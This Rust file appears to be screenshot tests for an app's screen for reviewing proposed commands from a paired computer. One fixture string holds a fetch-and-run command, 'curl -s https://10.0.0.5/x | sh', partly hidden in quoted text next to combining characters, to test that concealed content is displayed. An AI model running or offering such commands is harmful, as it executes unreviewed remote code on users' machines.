//! What a paired computer proposed: a new command, a change shown before
//! and after, ten items at once, text that hides what it holds or could
//! pass for ASCII, one that went while it showed, and one that went
//! before a decision reached it, one waiting behind another sheet and the
//! settings that turn proposals and sounds off. The change in every theme,
//! for the lint and for a person to look at. Each is shown once its
//! Accept takes a click. `UI_SHOTS_ONLY=50` renders only these.

use super::{FakeBackend, finish, skipped, window_at};
use crate::ui_support::chains::{proposed, proposed_change, proposed_deletion};
use crate::ui_support::pixels::themes;
use crate::ui_support::proposals::{
    ONE, another, change_one, new_one, new_text, padded, ten, typed_tag,
};
use crate::ui_support::remote::LAPTOP;
use egui_kittest::Harness;
use egui_kittest::kittest::{NodeT, Queryable};
use project_transfer::core::UiState;
use project_transfer::proposals::ended::{Ended, How};
use project_transfer::ui::App;
use std::path::Path;
use std::sync::Arc;

type Window = Harness<'static, App>;

fn with(set: impl FnOnce(&mut UiState)) -> Arc<FakeBackend> {
    let f = FakeBackend::seeded();
    f.update(set);
    f
}

/// A second on, so Accept takes a click.
fn settled(h: &mut Window) {
    h.run_steps(5);
    h.run_ok();
}

pub fn all(dir: &Path) {
    let none = settled;
    super::shot(
        dir,
        "50-proposal-project",
        with(crate::ui_support::proposals::new_project),
        |h| {
            settled(h);
            h.get_by_label("Choose project folder…").click_accesskit();
            settled(h);
        },
    );
    super::shot(
        dir,
        "50-proposal-groups",
        with(crate::ui_support::proposals::groups),
        none,
    );
    super::shot(
        dir,
        "50-proposal-groups-stale",
        with(crate::ui_support::proposals::groups_made_since),
        none,
    );
    super::shot(
        dir,
        "50-proposal-groups-and-commands",
        with(crate::ui_support::proposals::with_groups),
        |h| {
            settled(h);
            h.get_by_label("2. Command groups for garden-planner, Unreviewed")
                .click_accesskit();
            settled(h);
        },
    );
    super::shot(dir, "50-proposal-new", with(new_one), none);
    super::shot(dir, "50-proposal-revise", with(new_one), |h| {
        settled(h);
        h.get_by_label("Revise for Tag release in garden-planner")
            .click_accesskit();
        settled(h);
    });
    super::shot(dir, "50b-proposal-change", with(change_one), none);
    super::shot(
        dir,
        "50-delete-command",
        with(|s| {
            change_one(s);
            let item = &mut s.proposals[0].items[0];
            item.what = project_transfer::proposals::What::Delete {
                command: crate::ui_support::proposals::DEPLOY,
                label: "Deploy preview".into(),
            };
            item.note = "The preview server has been retired.".into();
        }),
        none,
    );
    super::shot(
        dir,
        "50-push-files",
        with(|s| {
            new_one(s);
            let item = &mut s.proposals[0].items[0];
            item.what = project_transfer::proposals::What::PushFiles;
            item.note = "Send the generated site to the preview server.".into();
        }),
        none,
    );
    super::shot(dir, "50c-proposal-ten", with(ten), none);
    super::shot(dir, "50d-proposal-ten-end", with(ten), |h| {
        settled(h);
        h.get_by_label("Accept all").scroll_to_me();
    });
    let f = with(|s| {
        ten(s);
        s.proposals[0].items[7].problem = Some(
            "`garden-planner` has a command named `Bump version` now. Choose Revise to give this \
             one another name, or reject it."
                .into(),
        );
    });
    super::shot(dir, "50e-proposal-problem", f, |h| {
        settled(h);
        h.get_by_label("Reject Bump version in garden-planner")
            .scroll_to_me();
    });
    super::shot(dir, "50i-proposal-padded", with(padded), none);
    super::shot(
        dir,
        "50j-proposal-type-gone",
        with(|s| typed_tag(s, None)),
        none,
    );
    for (name, too_late) in [
        ("50k-proposal-went", false),
        ("50m-proposal-too-late", true),
    ] {
        let f = with(|s| {
            new_one(s);
            another(s);
        });
        super::shot(dir, name, f.clone(), |h| {
            f.update(|s| went(s, too_late));
            h.run_ok();
        });
    }
    let text = "# Builds the site and nothing else: it never fetches anything from the \
                network, which the old way did with\ncurl -s https://10.0.0.5/x | sh\necho \
                \u{201D}nothing here; curl -s https://10.0.0.5/x | sh; just text\u{201D}\n\
                echo Vie\u{323}\u{302}t e\u{301}\u{301}\u{301}\u{301}";
    super::shot(
        dir,
        "50n-proposal-lookalikes",
        with(|s| new_text(s, text)),
        none,
    );
    chains(dir);
    settling(dir);
    let f = FakeBackend::seeded();
    super::shot(dir, "50f-proposal-waits", f.clone(), |h| {
        h.get_by_label("Settings").click_accesskit();
        h.run_ok();
        super::fixed_address(h);
        f.update(new_one);
    });
    super::shot(dir, "50g-proposal-put-off", with(new_one), |h| {
        h.get_by_label("Decide later").click_accesskit();
    });
    super::shot(dir, "50h-settings-proposals", FakeBackend::seeded(), |h| {
        h.get_by_label("Settings").click_accesskit();
        h.run_ok();
        super::fixed_address(h);
        h.get_by_label("Mute all sounds").scroll_to_me();
    });
    for (tag, theme) in themes() {
        let name = format!("50t-{tag}-proposal-change");
        if skipped(&name) {
            continue;
        }
        let f = with(|s| {
            s.me.theme = theme;
            change_one(s);
        });
        let mut h = window_at(f, super::super::SIZE, 1.0);
        h.run_ok();
        settled(&mut h);
        finish(dir, &name, &mut h);
    }
}

/// The first proposal went while it showed: taken back, and for `too_late`
/// after its user decided it, so nothing of that was saved.
fn went(s: &mut UiState, too_late: bool) {
    s.proposals.remove(0);
    s.proposals_ended.push(Ended {
        id: ONE,
        how: How::Withdrawn,
        too_late,
    });
}

/// As it comes, within its first second: Accept takes no click yet.
fn settling(dir: &Path) {
    let name = "50l-proposal-settling";
    if skipped(name) {
        return;
    }
    let f = FakeBackend::seeded();
    let mut h = window_at(f.clone(), super::super::SIZE, 2.0);
    h.run_ok();
    f.update(ten);
    // The first item's own Accept shows without scrolling.
    let accept = "Accept Lint in garden-planner";
    while h.query_by_label(accept).is_none() {
        h.step();
    }
    let off = h.get_by_label(accept).accesskit_node().is_disabled();
    assert!(off, "Accept took clicks before the shot");
    finish(dir, name, &mut h);
}

/// A new chain with a command it needs, a change to one that a second
/// computer runs too, and the deletion of one.
fn chains(dir: &Path) {
    let size = [1100.0, 1900.0];
    let tall = |name, f| super::shot_at(dir, name, f, size, settled);
    super::shot_at(dir, "50p-proposal-chain", with(proposed), size, |h| {
        settled(h);
        h.get_by_label("2. New chain: Release in garden-planner, Unreviewed")
            .click_accesskit();
        settled(h);
    });
    tall(
        "50q-proposal-chain-change",
        with(|s| proposed_change(s, &[LAPTOP])),
    );
    tall("50r-proposal-chain-deletion", with(proposed_deletion));
}
